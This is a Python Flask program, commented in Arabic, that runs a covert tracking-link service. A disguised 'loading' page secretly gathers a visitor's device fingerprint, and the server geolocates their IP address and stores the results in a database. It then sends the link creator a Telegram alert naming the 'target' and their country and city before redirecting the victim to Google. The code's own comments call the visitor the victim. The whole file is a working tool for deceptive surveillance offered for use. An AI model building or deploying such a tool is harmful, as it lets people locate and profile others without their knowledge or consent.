from flask import Flask, request, jsonify, render_template_string
import sqlite3
import requests
import json
import datetime

app = Flask(__name__)

# HTML صفحة لجمع البيانات
TRACKING_PAGE = """
<!DOCTYPE html>
<html>
<head>
    <title>جاري التحميل...</title>
    <meta charset="utf-8">
    <style>
        body { 
            font-family: Arial, sans-serif; 
            background: linear-gradient(135deg, #667eea 0%, #764ba2 100%);
            color: white; 
            text-align: center; 
            padding: 50px; 
        }
        .loader {
            border: 5px solid #f3f3f3;
            border-radius: 50%;
            border-top: 5px solid #3498db;
            width: 50px;
            height: 50px;
            animation: spin 2s linear infinite;
            margin: 20px auto;
        }
        @keyframes spin {
            0% { transform: rotate(0deg); }
            100% { transform: rotate(360deg); }
        }
    </style>
</head>
<body>
    <h1>🚀 جاري تحميل المحتوى...</h1>
    <div class="loader"></div>
    <p>يرجى الانتظار قليلاً</p>

    <script>
        // جمع المعلومات
        const deviceInfo = {
            userAgent: navigator.userAgent,
            platform: navigator.platform,
            language: navigator.language,
            languages: navigator.languages,
            screen: {
                width: screen.width,
                height: screen.height,
                colorDepth: screen.colorDepth
            },
            timezone: Intl.DateTimeFormat().resolvedOptions().timeZone,
            hardwareConcurrency: navigator.hardwareConcurrency,
            deviceMemory: navigator.deviceMemory,
            cookieEnabled: navigator.cookieEnabled,
            pdfViewerEnabled: navigator.pdfViewerEnabled,
            maxTouchPoints: navigator.maxTouchPoints
        };

        // إرسال البيانات
        fetch('/collect/{{link_id}}', {
            method: 'POST',
            headers: {
                'Content-Type': 'application/json',
            },
            body: JSON.stringify(deviceInfo)
        }).then(() => {
            // بعد إرسال البيانات، توجيه المستخدم
            setTimeout(() => {
                window.location.href = 'https://google.com';
            }, 2000);
        });
    </script>
</body>
</html>
"""

@app.route('/track/<link_id>')
def track_link(link_id):
    """عرض صفحة التتبع"""
    return render_template_string(TRACKING_PAGE.replace('{{link_id}}', link_id))

@app.route('/collect/<link_id>', methods=['POST'])
def collect_data(link_id):
    """جمع البيانات من الضحية"""
    try:
        # الحصول على بيانات الجهاز
        device_data = request.json
        ip_address = request.remote_addr
        
        # الحصول على الموقع من IP
        location_data = get_location_from_ip(ip_address)
        
        # حفظ البيانات في قاعدة البيانات
        save_collected_data(link_id, ip_address, device_data, location_data)
        
        # إرسال إشعار للتليجرام
        send_telegram_alert(link_id, device_data, location_data)
        
        return jsonify({"status": "success"})
    
    except Exception as e:
        print(f"Error collecting data: {e}")
        return jsonify({"status": "error"})

def get_location_from_ip(ip):
    """الحصول على الموقع من عنوان IP"""
    try:
        response = requests.get(f'http://ip-api.com/json/{ip}')
        data = response.json()
        return {
            'country': data.get('country', 'Unknown'),
            'city': data.get('city', 'Unknown'),
            'region': data.get('regionName', 'Unknown'),
            'lat': data.get('lat', 'Unknown'),
            'lon': data.get('lon', 'Unknown'),
            'isp': data.get('isp', 'Unknown')
        }
    except:
        return {'country': 'Unknown', 'city': 'Unknown'}

def save_collected_data(link_id, ip, device_data, location_data):
    """حفظ البيانات المجمعة"""
    conn = sqlite3.connect('king_kutaiba.db')
    cursor = conn.cursor()
    
    cursor.execute(
        """INSERT INTO collected_data 
        (link_id, ip_address, user_agent, country, city, device_info, screen_info, location_data) 
        VALUES (?, ?, ?, ?, ?, ?, ?, ?)""",
        (link_id, ip, device_data.get('userAgent'), 
         location_data.get('country'), location_data.get('city'),
         json.dumps(device_data), 
         json.dumps(device_data.get('screen', {})),
         json.dumps(location_data))
    )
    
    # تحديث عدد النقرات
    cursor.execute(
        "UPDATE tracking_links SET click_count = click_count + 1 WHERE link_id = ?",
        (link_id,)
    )
    
    conn.commit()
    conn.close()

def send_telegram_alert(link_id, device_data, location_data):
    """إرسال إشعار للتليجرام"""
    try:
        # الحصول على معلومات الرابط
        conn = sqlite3.connect('king_kutaiba.db')
        cursor = conn.cursor()
        cursor.execute(
            "SELECT user_id, target_name FROM tracking_links WHERE link_id = ?",
            (link_id,)
        )
        link_info = cursor.fetchone()
        conn.close()
        
        if link_info:
            user_id, target_name = link_info
            
            message = f"""
            🎯 **تم جمع بيانات جديدة!**

            🎯 الهدف: {target_name}
            🌍 الدولة: {location_data.get('country', 'Unknown')}
            🏙️ المدينة: {location_data.get('city', 'Unknown')}
            📱 الجهاز: {device_data.get('platform', 'Unknown')}
            🌐 المتصفح: {device_data.get('userAgent', 'Unknown')[:50]}...
            🖥️ الشاشة: {device_data.get('screen', {}).get('width', 'Unknown')}x{device_data.get('screen', {}).get('height', 'Unknown')}
            ⏰ الوقت: {datetime.datetime.now().strftime('%Y-%m-%d %H:%M:%S')}

            🔍 للمزيد من التفاصيل، استخدم /stats
            """
            
            # إرسال الرسالة للمستخدم
            requests.post(
                f"https://api.telegram.org/bot{BOT_TOKEN}/sendMessage",
                json={
                    'chat_id': user_id,
                    'text': message,
                    'parse_mode': 'Markdown'
                }
            )
    except Exception as e:
        print(f"Error sending telegram alert: {e}")

if __name__ == '__main__':
    app.run(host='0.0.0.0', port=5000)
